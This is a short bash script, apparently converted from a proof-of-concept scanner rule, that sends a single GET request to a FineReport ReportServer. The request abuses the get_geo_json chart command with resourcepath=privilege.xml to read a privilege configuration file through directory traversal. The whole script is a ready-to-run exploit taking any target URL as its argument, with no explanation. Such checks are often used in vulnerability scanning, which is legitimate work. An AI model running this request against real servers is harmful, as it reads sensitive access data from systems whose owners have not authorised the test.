#!/bin/bash
# Converted from pocs\finereport-directory-traversal.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/report/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml"
